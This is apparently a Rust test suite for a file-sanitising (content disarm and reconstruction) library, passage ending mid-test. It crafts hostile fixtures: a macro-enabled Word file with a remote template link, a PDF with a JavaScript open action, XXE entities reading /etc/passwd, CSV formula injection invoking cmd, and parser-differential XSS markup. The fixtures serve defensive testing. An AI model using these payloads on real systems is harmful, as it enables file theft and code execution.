use std::io::{Cursor, Read, Write};

use base64::Engine as _;
use gantry_models::{
    lookup_cdr_id, ArchiveManifest, CdrOutcome, CdrPolicy, PolicyAction, ProcessingResultCode,
};
use gantry_services::cdr::protect_bytes;
use image::{DynamicImage, ImageFormat, Rgba, RgbaImage};
use lopdf::{dictionary, Document, Object, Stream};
use zip::write::SimpleFileOptions;
use zip::{ZipArchive, ZipWriter};

fn make_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut zw = ZipWriter::new(&mut buf);
        let opts = SimpleFileOptions::default();
        for (name, content) in entries {
            zw.start_file(*name, opts).unwrap();
            zw.write_all(content).unwrap();
        }
        zw.finish().unwrap();
    }
    buf.into_inner()
}

fn make_sample_rgba(w: u32, h: u32) -> DynamicImage {
    let mut img = RgbaImage::new(w, h);
    for y in 0..h {
        for x in 0..w {
            img.put_pixel(
                x,
                y,
                Rgba([((x * 31) % 255) as u8, ((y * 29) % 255) as u8, 180, 255]),
            );
        }
    }
    DynamicImage::ImageRgba8(img)
}

fn encode_image(img: &DynamicImage, fmt: ImageFormat) -> Vec<u8> {
    let mut out = Cursor::new(Vec::new());
    match fmt {
        ImageFormat::Jpeg => {
            img.to_rgb8().write_to(&mut out, ImageFormat::Jpeg).unwrap();
        }
        ImageFormat::WebP => {
            let rgba = img.to_rgba8();
            let enc = image::codecs::webp::WebPEncoder::new_lossless(&mut out);
            enc.encode(
                rgba.as_raw(),
                rgba.width(),
                rgba.height(),
                image::ExtendedColorType::Rgba8,
            )
            .unwrap();
        }
        ImageFormat::Gif => {
            let rgba = img.to_rgba8();
            let mut enc = image::codecs::gif::GifEncoder::new(&mut out);
            enc.encode_frame(image::Frame::new(rgba)).unwrap();
        }
        ImageFormat::Bmp => {
            img.to_rgb8().write_to(&mut out, ImageFormat::Bmp).unwrap();
        }
        _ => {
            img.write_to(&mut out, fmt).unwrap();
        }
    }
    out.into_inner()
}

fn make_dirty_real_jpeg() -> Vec<u8> {
    let base = encode_image(&make_sample_rgba(8, 8), ImageFormat::Jpeg);
    assert!(base.starts_with(&[0xFF, 0xD8]));
    let mut dirty = Vec::with_capacity(base.len() + 128);
    dirty.extend_from_slice(&[0xFF, 0xD8]);
    // Inject APP1 EXIF
    let exif = b"Exif\x00\x00SecretAuthorGPS=37.77,-122.41";
    dirty.extend_from_slice(&[0xFF, 0xE1]);
    dirty.extend_from_slice(&((exif.len() + 2) as u16).to_be_bytes());
    dirty.extend_from_slice(exif);
    // Inject COM comment
    let com = b"Created by HiddenTool";
    dirty.extend_from_slice(&[0xFF, 0xFE]);
    dirty.extend_from_slice(&((com.len() + 2) as u16).to_be_bytes());
    dirty.extend_from_slice(com);
    // Append rest of valid JPEG
    dirty.extend_from_slice(&base[2..]);
    // Append trailing polyglot bytes after FF D9
    dirty.extend_from_slice(b"PK\x03\x04TRAILING_JPEG_POLYGLOT");
    dirty
}

fn crc32_ieee(data: &[u8]) -> u32 {
    let mut crc = 0xFFFF_FFFFu32;
    for &b in data {
        crc ^= b as u32;
        for _ in 0..8 {
            if (crc & 1) != 0 {
                crc = (crc >> 1) ^ 0xEDB8_8320;
            } else {
                crc >>= 1;
            }
        }
    }
    !crc
}

fn make_png_chunk(chunk_type: &[u8; 4], data: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(12 + data.len());
    out.extend_from_slice(&(data.len() as u32).to_be_bytes());
    out.extend_from_slice(chunk_type);
    out.extend_from_slice(data);
    let mut crc_input = Vec::with_capacity(4 + data.len());
    crc_input.extend_from_slice(chunk_type);
    crc_input.extend_from_slice(data);
    out.extend_from_slice(&crc32_ieee(&crc_input).to_be_bytes());
    out
}

fn make_dirty_real_png() -> Vec<u8> {
    let base = encode_image(&make_sample_rgba(8, 8), ImageFormat::Png);
    let iend_pos = base.windows(4).position(|w| w == b"IEND").unwrap() - 4;
    let mut dirty = Vec::with_capacity(base.len() + 128);
    dirty.extend_from_slice(&base[..iend_pos]);
    dirty.extend_from_slice(&make_png_chunk(b"tEXt", b"Author\x00InternalSecret"));
    dirty.extend_from_slice(&make_png_chunk(b"eXIf", b"MM\x00\x2aCameraSerial123"));
    dirty.extend_from_slice(&base[iend_pos..]);
    dirty.extend_from_slice(b"TRAILING_PNG_POLYGLOT");
    dirty
}

fn make_dirty_real_gif() -> Vec<u8> {
    let base = encode_image(&make_sample_rgba(8, 8), ImageFormat::Gif);
    assert_eq!(*base.last().unwrap(), 0x3B);
    let mut dirty = Vec::with_capacity(base.len() + 64);
    dirty.extend_from_slice(&base[..base.len() - 1]);
    // Inject GIF Comment Extension (0x21 0xFE)
    let comment = b"Secret GIF Comment";
    dirty.push(0x21);
    dirty.push(0xFE);
    dirty.push(comment.len() as u8);
    dirty.extend_from_slice(comment);
    dirty.push(0x00);
    // Trailer
    dirty.push(0x3B);
    // Trailing polyglot
    dirty.extend_from_slice(b"TRAILING_GIF_POLYGLOT");
    dirty
}

fn make_dirty_real_bmp() -> Vec<u8> {
    let mut dirty = encode_image(&make_sample_rgba(8, 8), ImageFormat::Bmp);
    dirty.extend_from_slice(b"TRAILING_BMP_POLYGLOT");
    dirty
}

fn make_dirty_real_webp() -> Vec<u8> {
    let base = encode_image(&make_sample_rgba(8, 8), ImageFormat::WebP);
    // Inject EXIF chunk inside RIFF payload + update RIFF size + trailing polyglot
    let exif_payload = b"Exif\x00\x00SecretWebPAuthor";
    let mut chunks = base[12..].to_vec();
    chunks.extend_from_slice(b"EXIF");
    chunks.extend_from_slice(&(exif_payload.len() as u32).to_le_bytes());
    chunks.extend_from_slice(exif_payload);
    if exif_payload.len() % 2 == 1 {
        chunks.push(0);
    }
    let mut dirty = Vec::with_capacity(12 + chunks.len() + 32);
    dirty.extend_from_slice(b"RIFF");
    dirty.extend_from_slice(&((4 + chunks.len()) as u32).to_le_bytes());
    dirty.extend_from_slice(b"WEBP");
    dirty.extend_from_slice(&chunks);
    dirty.extend_from_slice(b"TRAILING_WEBP_POLYGLOT");
    dirty
}

fn make_rich_dirty_docm() -> Vec<u8> {
    let nested_docx = make_zip(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>"#,
        ),
        (
            "word/document.xml",
            br#"<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>Nested Report Text</w:t></w:r></w:p></w:body>
</w:document>"#,
        ),
        (
            "docProps/core.xml",
            br#"<?xml version="1.0" encoding="UTF-8"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/">
  <dc:creator>NestedSecretAuthor</dc:creator>
</cp:coreProperties>"#,
        ),
    ]);

    let dirty_png = make_dirty_real_png();

    let content_types = r#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Default Extension="png" ContentType="image/png"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>
  <Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>
  <Override PartName="/word/comments.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.comments+xml"/>
  <Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>
  <Override PartName="/docProps/app.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/>
  <Override PartName="/docProps/custom.xml" ContentType="application/vnd.openxmlformats-officedocument.custom-properties+xml"/>
</Types>"#;

    let root_rels = r#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/>
  <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/extended-properties" Target="docProps/app.xml"/>
  <Relationship Id="rId4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/custom-properties" Target="docProps/custom.xml"/>
</Relationships>"#;

    let doc_rels = r#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>
  <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/comments" Target="comments.xml"/>
  <Relationship Id="rId4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/logo.png"/>
</Relationships>"#;

    let doc_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>Board Quarterly Report</w:t></w:r></w:p>
    <w:p>
      <w:ins w:id="1" w:author="Bob"><w:r><w:t>Approved Addition</w:t></w:r></w:ins>
      <w:del w:id="2" w:author="Bob"><w:r><w:delText>Deleted Secret</w:delText></w:r></w:del>
    </w:p>
    <w:p>
      <w:commentRangeStart w:id="0"/>
      <w:r><w:rPr><w:vanish/></w:rPr><w:t>Unhidden Text</w:t></w:r>
      <w:commentRangeEnd w:id="0"/>
      <w:r><w:commentReference w:id="0"/></w:r>
    </w:p>
    <w:p>
      <w:r><w:fldChar w:fldCharType="begin"/></w:r>
      <w:r><w:instrText>DOCPROPERTY Author</w:instrText></w:r>
      <w:r><w:fldChar w:fldCharType="separate"/></w:r>
      <w:r><w:t>Cached Display</w:t></w:r>
      <w:r><w:fldChar w:fldCharType="end"/></w:r>
    </w:p>
    <w:p><w:hyperlink w:anchor="sec1"><w:r><w:t>Jump Link</w:t></w:r></w:hyperlink></w:p>
  </w:body>
</w:document>"#;

    let settings_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:trackRevisions/>
</w:settings>"#;

    let core_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/">
  <dc:title>Secret Q4 Plan</dc:title>
  <dc:creator>Alice SecretAuthor</dc:creator>
  <cp:lastModifiedBy>Bob SecretEditor</cp:lastModifiedBy>
</cp:coreProperties>"#;

    let app_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties">
  <Application>Microsoft Word</Application>
  <Company>SecretCorp</Company>
  <Manager>VP Secret</Manager>
</Properties>"#;

    let custom_xml = r#"<?xml version="1.0" encoding="UTF-8"?><Properties><property name="SecretTag">TopSecret</property></Properties>"#;
    let comments_xml = r#"<?xml version="1.0" encoding="UTF-8"?><w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:comment w:id="0"><w:p><w:r><w:t>Internal review note</w:t></w:r></w:p></w:comment></w:comments>"#;

    make_zip(&[
        ("[Content_Types].xml", content_types.as_bytes()),
        ("_rels/.rels", root_rels.as_bytes()),
        ("word/document.xml", doc_xml.as_bytes()),
        ("word/settings.xml", settings_xml.as_bytes()),
        ("word/_rels/document.xml.rels", doc_rels.as_bytes()),
        ("word/vbaProject.bin", b"FAKE_VBA_BYTES"),
        ("word/activeX/activeX1.bin", b"FAKE_ACTIVEX"),
        ("word/comments.xml", comments_xml.as_bytes()),
        ("word/fonts/font1.odttf", b"FAKE_FONT"),
        ("word/media/logo.png", &dirty_png),
        ("word/embeddings/nested.docx", &nested_docx),
        ("_xmlsignatures/sig1.xml", b"<Signature/>"),
        ("docProps/core.xml", core_xml.as_bytes()),
        ("docProps/app.xml", app_xml.as_bytes()),
        ("docProps/custom.xml", custom_xml.as_bytes()),
        ("evil_non_ecma/payload.bin", b"NON_SPEC_PAYLOAD"),
    ])
}

fn make_lopdf_dirty_pdf() -> Vec<u8> {
    let mut doc = Document::with_version("1.7");

    let pages_id = doc.new_object_id();
    let font_id = doc.add_object(dictionary! {
        "Type" => "Font",
        "Subtype" => "Type1",
        "BaseFont" => "Helvetica",
    });
    let content_stream = Stream::new(
        dictionary! {},
        b"BT /F1 12 Tf 72 720 Td (Confidential Revenue Report) Tj ET".to_vec(),
    );
    let content_id = doc.add_object(content_stream);

    let uri_annot_id = doc.add_object(dictionary! {
        "Type" => "Annot",
        "Subtype" => "Link",
        "Rect" => vec![0.into(), 0.into(), 100.into(), 20.into()],
        "A" => dictionary! {
            "S" => "URI",
            "URI" => Object::string_literal("https://evil.example/track"),
        },
    });

    let page_id = doc.add_object(dictionary! {
        "Type" => "Page",
        "Parent" => pages_id,
        "MediaBox" => vec![0.into(), 0.into(), 612.into(), 792.into()],
        "Contents" => content_id,
        "Resources" => dictionary! {
            "Font" => dictionary! {
                "F1" => font_id,
            },
        },
        "Annots" => vec![uri_annot_id.into()],
    });

    doc.objects.insert(
        pages_id,
        Object::Dictionary(dictionary! {
            "Type" => "Pages",
            "Kids" => vec![page_id.into()],
            "Count" => 1,
        }),
    );

    let js_action_id = doc.add_object(dictionary! {
        "S" => "JavaScript",
        "JS" => Object::string_literal("app.alert('pwned')"),
    });

    let acroform_id = doc.add_object(dictionary! {
        "Fields" => vec![],
        "XFA" => Object::string_literal("<xdp/>"),
    });

    let xmp_id = doc.add_object(Stream::new(
        dictionary! { "Type" => "Metadata", "Subtype" => "XML" },
        b"<x:xmpmeta>SecretAuthor</x:xmpmeta>".to_vec(),
    ));

    let catalog_id = doc.add_object(dictionary! {
        "Type" => "Catalog",
        "Pages" => pages_id,
        "OpenAction" => js_action_id,
        "AcroForm" => acroform_id,
        "Metadata" => xmp_id,
    });

    let info_id = doc.add_object(dictionary! {
        "Author" => Object::string_literal("Alice Secret"),
        "Creator" => Object::string_literal("Internal Generator"),
    });

    // Deliberate unreachable orphan object to test pruning (1010)
    let _orphan_id = doc.add_object(dictionary! {
        "OrphanSecret" => Object::string_literal("unreachable payload"),
    });

    doc.trailer.set("Root", catalog_id);
    doc.trailer.set("Info", info_id);

    let mut buf = Vec::new();
    doc.save_to(&mut buf).unwrap();
    buf
}

fn assert_idempotent_pass2(bytes: &[u8], file_type: &str, filename: &str, policy: &CdrPolicy) {
    let (rep2, out2) = protect_bytes(bytes, file_type, filename, policy);
    assert_eq!(
        rep2.outcome,
        CdrOutcome::Clean,
        "Pass 2 on {filename} must be Clean, got {:?} (sanitisations={:?}, remedies={:?}, issues={:?})",
        rep2.outcome,
        rep2.sanitisation_items,
        rep2.remedy_items,
        rep2.issue_items,
    );
    assert_eq!(
        rep2.result_code,
        ProcessingResultCode::NoThreatDetected.code()
    );
    assert!(
        rep2.sanitisation_items.is_empty(),
        "Pass 2 on {filename} emitted sanitisation_items: {:?}",
        rep2.sanitisation_items
    );
    assert!(
        rep2.remedy_items.is_empty(),
        "Pass 2 on {filename} emitted remedy_items: {:?}",
        rep2.remedy_items
    );
    assert!(
        rep2.issue_items.is_empty(),
        "Pass 2 on {filename} emitted issue_items: {:?}",
        rep2.issue_items
    );
    assert!(out2.is_some());
}

#[test]
fn ooxml_docm_rebuild_fidelity_and_strict_idempotency() {
    let policy = CdrPolicy::preset_default();
    let docm = make_rich_dirty_docm();

    let (rep1, out1_opt) = protect_bytes(&docm, "document/office/word", "report.docm", &policy);
    assert_eq!(rep1.outcome, CdrOutcome::Sanitised);
    assert_eq!(rep1.result_code, ProcessingResultCode::Sanitised.code());
    assert_eq!(rep1.sanitized_filename, "report.docx");
    assert!(rep1.complexity_level > 0.0);

    // Verify stable catalogue numeric IDs were emitted
    let san_ids: Vec<u32> = rep1.sanitisation_items.iter().map(|i| i.item_id).collect();
    for expected in [
        2001, 2002, 2004, 2007, 2008, 2009, 2010, 2011, 2012, 2013, 2016,
    ] {
        assert!(
            san_ids.contains(&expected),
            "Expected OOXML sanitisation item_id {expected} ({:?}), got {san_ids:?}",
            lookup_cdr_id(expected)
        );
    }
    assert!(rep1.remedy_items.iter().any(|i| i.item_id == 2015));
    assert!(rep1.allowed_items.iter().any(|i| i.item_id == 2014));

    let clean_bytes = out1_opt.expect("rebuilt docx bytes");
    let mut z = ZipArchive::new(Cursor::new(&clean_bytes)).expect("valid rebuilt ZIP");
    let names: Vec<String> = (0..z.len())
        .map(|i| z.by_index(i).unwrap().name().unwrap().to_string())
        .collect();
    assert!(!names.iter().any(|n| n.contains("vbaProject")));
    assert!(!names.iter().any(|n| n.contains("activeX")));
    assert!(!names.iter().any(|n| n.contains("comments.xml")));
    assert!(!names.iter().any(|n| n.contains("custom.xml")));
    assert!(!names.iter().any(|n| n.contains("_xmlsignatures")));
    assert!(!names.iter().any(|n| n.contains("evil_non_ecma")));
    assert!(names.contains(&"word/media/logo.png".to_string()));
    assert!(names.contains(&"word/embeddings/nested.docx".to_string()));

    // Fidelity checks on word/document.xml
    let mut doc_xml = String::new();
    z.by_name("word/document.xml")
        .unwrap()
        .read_to_string(&mut doc_xml)
        .unwrap();
    assert!(doc_xml.contains("Board Quarterly Report"));
    assert!(doc_xml.contains("Approved Addition"));
    assert!(doc_xml.contains("Unhidden Text"));
    assert!(doc_xml.contains("Cached Display"));
    assert!(doc_xml.contains("Jump Link"));
    assert!(!doc_xml.contains("Deleted Secret"));
    assert!(!doc_xml.contains("<w:ins"));
    assert!(!doc_xml.contains("<w:del"));
    assert!(!doc_xml.contains("vanish"));
    assert!(!doc_xml.contains("instrText"));

    // Scrubbed core.xml & app.xml retain valid XML structure without private metadata
    let mut core_out = String::new();
    z.by_name("docProps/core.xml")
        .unwrap()
        .read_to_string(&mut core_out)
        .unwrap();
    assert!(!core_out.contains("Alice SecretAuthor"));
    assert!(!core_out.contains("Secret Q4 Plan"));

    let mut app_out = String::new();
    z.by_name("docProps/app.xml")
        .unwrap()
        .read_to_string(&mut app_out)
        .unwrap();
    assert!(app_out.contains("Microsoft Word"));
    assert!(!app_out.contains("SecretCorp"));
    assert!(!app_out.contains("VP Secret"));

    // Embedded logo.png is valid decodable image with metadata/trailing stripped
    let mut logo_bytes = Vec::new();
    z.by_name("word/media/logo.png")
        .unwrap()
        .read_to_end(&mut logo_bytes)
        .unwrap();
    let decoded_logo = image::load_from_memory(&logo_bytes).expect("valid re-encoded PNG");
    assert_eq!(decoded_logo.width(), 8);
    assert_eq!(decoded_logo.height(), 8);
    assert!(!logo_bytes.windows(8).any(|w| w == b"TRAILING"));

    // Pass 2: Strict idempotency!
    assert_idempotent_pass2(&clean_bytes, "document/office/word", "report.docx", &policy);
}

#[test]
fn lopdf_pdf_rebuild_fidelity_and_strict_idempotency() {
    let policy = CdrPolicy::preset_default();
    let dirty_pdf = make_lopdf_dirty_pdf();

    let (rep1, out1_opt) = protect_bytes(&dirty_pdf, "document/pdf", "quarterly.pdf", &policy);
    assert_eq!(rep1.outcome, CdrOutcome::Sanitised);
    assert_eq!(rep1.result_code, ProcessingResultCode::Sanitised.code());
    assert!(rep1.complexity_level > 0.0);

    let san_ids: Vec<u32> = rep1.sanitisation_items.iter().map(|i| i.item_id).collect();
    for expected in [1001, 1002, 1003, 1005, 1007] {
        assert!(
            san_ids.contains(&expected),
            "Expected PDF sanitisation item_id {expected}, got {san_ids:?}"
        );
    }
    assert!(
        rep1.remedy_items.iter().any(|i| i.item_id == 1010),
        "Expected PDF-PRUNE (1010) remedy item"
    );

    let clean_pdf = out1_opt.expect("rebuilt PDF bytes");
    let parsed = Document::load_mem(&clean_pdf).expect("rebuilt PDF must parse cleanly with lopdf");
    assert!(!parsed.trailer.has(b"Info"));

    // Verify legitimate page text preserved and threats eliminated
    let raw_str = String::from_utf8_lossy(&clean_pdf);
    assert!(raw_str.contains("Confidential Revenue Report"));
    assert!(!raw_str.contains("/JavaScript"));
    assert!(!raw_str.contains("/OpenAction"));
    assert!(!raw_str.contains("/AcroForm"));
    assert!(!raw_str.contains("/XFA"));
    assert!(!raw_str.contains("Alice Secret"));
    assert!(!raw_str.contains("unreachable payload"));

    // Pass 2: Strict idempotency!
    assert_idempotent_pass2(&clean_pdf, "document/pdf", "quarterly.pdf", &policy);
}

#[test]
fn html_and_svg_rebuild_fidelity_and_strict_idempotency() {
    let policy = CdrPolicy::preset_default();

    let html = br#"<!DOCTYPE html><html><body onload="evil()"><h1>Clean Title</h1><script>alert(1)</script><iframe src="https://bad.test"></iframe><a href="javascript:pwn()">Go</a></body></html>"#;
    let (h_rep, h_out) = protect_bytes(html, "code/html", "page.html", &policy);
    assert_eq!(h_rep.outcome, CdrOutcome::Sanitised);
    let h_clean = h_out.unwrap();
    let h_str = String::from_utf8_lossy(&h_clean);
    assert!(h_str.contains("Clean Title"));
    assert!(!h_str.to_ascii_lowercase().contains("<script"));
    assert_idempotent_pass2(&h_clean, "code/html", "page.html", &policy);

    let svg = br#"<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg" onload="bad()"><circle cx="10" cy="10" r="5"/><script>alert(1)</script><foreignObject><div/></foreignObject><a xlink:href="vbscript:x">x</a></svg>"#;
    let (s_rep, s_out) = protect_bytes(svg, "image/svg", "icon.svg", &policy);
    assert_eq!(s_rep.outcome, CdrOutcome::Sanitised);
    let s_clean = s_out.unwrap();
    let s_str = String::from_utf8_lossy(&s_clean);
    assert!(s_str.contains("<circle"));
    assert!(!s_str.contains("<!ENTITY"));
    assert_idempotent_pass2(&s_clean, "image/svg", "icon.svg", &policy);
}

#[test]
fn csv_formulas_are_neutralised_whatever_separator_the_spreadsheet_uses() {
    let policy = CdrPolicy::preset_default();
    let clean = |csv: &str| {
        let (report, out) = protect_bytes(csv.as_bytes(), "text/csv", "a.csv", &policy);
        (report.outcome, String::from_utf8(out.unwrap()).unwrap())
    };
    for (csv, expected) in [
        (
            "a,b\nx;=cmd|'/c calc'!A1,1\n",
            "a,b\nx;'=cmd|'/c calc'!A1,1\n",
        ),
        ("a;b\nx,=HYPERLINK(1);1\n", "a;b\nx,'=HYPERLINK(1);1\n"),
        ("a,b\nx\t @SUM(1),1\n", "a,b\nx\t' @SUM(1),1\n"),
        ("a,b\n1,\"x;\"\"=cmd|1\"\n", "a,b\n1,\"x;'\"\"=cmd|1\"\n"),
        ("a,b\nx;=A1,cmd|1\n", "a,b\nx;'=A1,cmd|1\n"),
        ("a,b\n1,\"x\n=cmd|1\"\n", "a,b\n1,\"x\n'=cmd|1\"\n"),
    ] {
        let (outcome, out) = clean(csv);
        assert_eq!((outcome, out.as_str()), (CdrOutcome::Sanitised, expected));
        assert_eq!(clean(&out), (CdrOutcome::Clean, out.clone()));
    }
    for csv in [
        "name,phone\nSmith; +61 400 000 000,\"x\n- first\"\n",
        // Not ASCII within the first four bytes, where `sep=` is looked for.
        "a\u{e9}\u{e9},b\n",
    ] {
        assert_eq!(clean(csv), (CdrOutcome::Clean, csv.to_string()));
    }
    // Removing NUL bytes must not reveal another kind of file.
    for hidden in [
        &b"\0PK\x03\x04a,b"[..],
        b"\0PK\x05\x06a,b",
        b"a,<html><script>x()</script>\0\n",
        b"a,b\n1,%P\0DF-1.4\n",
    ] {
        let (report, _) = protect_bytes(hidden, "text/csv", "a.csv", &policy);
        assert_eq!(report.outcome, CdrOutcome::Disallowed);
    }
    // Rows that end in a lone carriage return.
    let (_, once) = clean("\t\u{8}x\ra,\u{5}b\t=1\n");
    assert_eq!(clean(&once), (CdrOutcome::Clean, once.clone()));
}

/// Each of these ran in a real browser while a cleaner that read markup differently from browsers
/// reported the page as clean.
#[test]
fn html_that_browsers_read_differently_is_still_disarmed() {
    // The outputs were loaded in Chromium to confirm that nothing in them runs.
    for (markup, cleaned) in [
        (
            r#"<img src=x onerror=run() <x>"#,
            r#"&lt;img src=x onerror=run() <x>"#,
        ),
        (r#"<script <x>run()</script>"#, r#"&lt;script <x>run()"#),
        (
            r#"<iframe srcdoc="<script>run()</script>" <x></iframe>"#,
            r#"&lt;iframe srcdoc="" <x>"#,
        ),
        (r#"<!--><script>run()</script>-->"#, r#"-->"#),
        (r#"<!---><script>run()</script>-->"#, r#"-->"#),
        (r#"<!-- --!><script>run()</script>-->"#, r#"-->"#),
        (r#"<![CDATA[><script>run()</script>]]>"#, r#"]]>"#),
        (r#"<?xml version="1.0" ><script>run()</script>?>"#, r#"?>"#),
        (
            r#"<textarea><a href="</textarea><img src=x onerror=run()>"></textarea>"#,
            r#"<textarea>&lt;a href="</textarea><img src=x>"></textarea>"#,
        ),
        (
            r#"<noscript><a href="</noscript><img src=x onerror=run()>"></noscript>"#,
            r#"<a href="</noscript><img src=x onerror=run()>">"#,
        ),
        (
            r#"<xmp><a href="</xmp><img src=x onerror=run()>"></xmp>"#,
            r#"<a href="</xmp><img src=x onerror=run()>">"#,
        ),
        (
            r#"<noframes><a href="</noframes><img src=x onerror=run()>"></noframes>"#,
            r#"<a href="</noframes><img src=x onerror=run()>">"#,
        ),
    ] {
        let page = |body: &str| format!("<html><body><p>Hello</p>{body}</body></html>");
        let input = page(markup);
        let policy = CdrPolicy::preset_default();
        let (report, out) = protect_bytes(input.as_bytes(), "code/html", "a.html", &policy);
        assert_eq!(report.outcome, CdrOutcome::Sanitised, "{markup}");
        assert_eq!(String::from_utf8(out.unwrap()).unwrap(), page(cleaned));
        let strict = CdrPolicy::preset_strict();
        let (report, _) = protect_bytes(input.as_bytes(), "code/html", "a.html", &strict);
        assert_ne!(report.outcome, CdrOutcome::Clean, "{markup}");
    }
}

#[test]
fn ordinary_doctypes_are_kept_and_ones_that_define_entities_are_not() {
    let strict = CdrPolicy::preset_strict();
    let page = |doctype: &str| format!("{doctype}<html><body><p>Hello</p></body></html>");
    for doctype in [
        "<!DOCTYPE html>",
        "<!doctype HTML >",
        r#"<!DOCTYPE html SYSTEM "about:legacy-compat">"#,
        r#"<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN">"#,
        "<!DOCTYPE html PUBLIC \"-//W3C//DTD XHTML 1.0 Transitional//EN\"\n \"http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd\">",
    ] {
        for policy in [&strict, &CdrPolicy::preset_default()] {
            let (report, _) = protect_bytes(page(doctype).as_bytes(), "code/html", "a.html", policy);
            assert_eq!(report.outcome, CdrOutcome::Clean, "{doctype}");
        }
    }
    for doctype in [
        r#"<!DOCTYPE html [<!ENTITY x SYSTEM "file:///etc/passwd">]>"#,
        r#"<!DOCTYPE html SYSTEM "http://evil.example/x.dtd">"#,
        r#"<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org.evil.example/x.dtd">"#,
        r#"<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/x.dtd" [<!ENTITY x "y">]>"#,
        "<!DOCTYPE svg>",
    ] {
        let (report, _) = protect_bytes(page(doctype).as_bytes(), "code/html", "a.html", &strict);
        assert_eq!(report.outcome, CdrOutcome::Disallowed, "{doctype}");
    }
    // An image reader may fetch the file that a web browser ignores.
    let svg = r#"<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd"><svg xmlns="http://www.w3.org/2000/svg"/>"#;
    let (report, _) = protect_bytes(svg.as_bytes(), "image/svg", "a.svg", &strict);
    assert_eq!(report.outcome, CdrOutcome::Disallowed);
}

#[test]
fn a_blank_first_row_does_not_hide_the_separator() {
    let policy = CdrPolicy::preset_default();
    let table = "name;value\n\"Smith; John\";42\n";
    for blank in [" \n", "\u{c}\n", "\0 \n"] {
        let csv = format!("{blank}{table}");
        let (report, _) = protect_bytes(csv.as_bytes(), "text/csv", "a.csv", &policy);
        assert_ne!(
            report.outcome,
            CdrOutcome::Disallowed,
            "{blank:?} {report:?}"
        );
    }
    // Found by fuzzing: a tab among characters that cleaning removes.
    let (_, cleaned) = protect_bytes(b"\t\x0c\0\0\0", "text/csv", "a.csv", &policy);
    let (again, _) = protect_bytes(&cleaned.unwrap(), "text/csv", "a.csv", &policy);
    assert_eq!(again.outcome, CdrOutcome::Clean, "{again:?}");
}

#[test]
fn all_five_image_formats_pixel_reencode_and_strict_idempotency() {
    let policy = CdrPolicy::preset_default();

    let cases: Vec<(&str, &str, Vec<u8>)> = vec![
        ("image/jpeg", "photo.jpg", make_dirty_real_jpeg()),
        ("image/png", "diagram.png", make_dirty_real_png()),
        ("image/gif", "anim.gif", make_dirty_real_gif()),
        ("image/bmp", "bitmap.bmp", make_dirty_real_bmp()),
        ("image/webp", "graphic.webp", make_dirty_real_webp()),
    ];

    for (mime, fname, dirty) in cases {
        let (rep1, out1_opt) = protect_bytes(&dirty, mime, fname, &policy);
        assert_eq!(
            rep1.outcome,
            CdrOutcome::Sanitised,
            "{fname} should be Sanitised"
        );
        assert!(
            rep1.sanitisation_items
                .iter()
                .any(|i| i.item_id == 4002 || i.item_id == 4001),
            "{fname} expected 4001/4002 sanitisation item"
        );
        assert!(
